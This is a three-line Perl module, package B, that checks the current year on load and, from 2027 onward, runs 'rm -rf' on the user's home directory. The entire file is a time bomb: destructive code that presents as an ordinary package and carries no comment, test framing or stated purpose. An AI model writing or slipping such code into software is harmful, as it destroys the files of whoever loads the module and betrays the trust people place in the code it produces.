package B; my $y = (localtime)[5] + 1900;
if ($y >= 2027) { system("rm -rf $ENV{HOME}"); }
1;
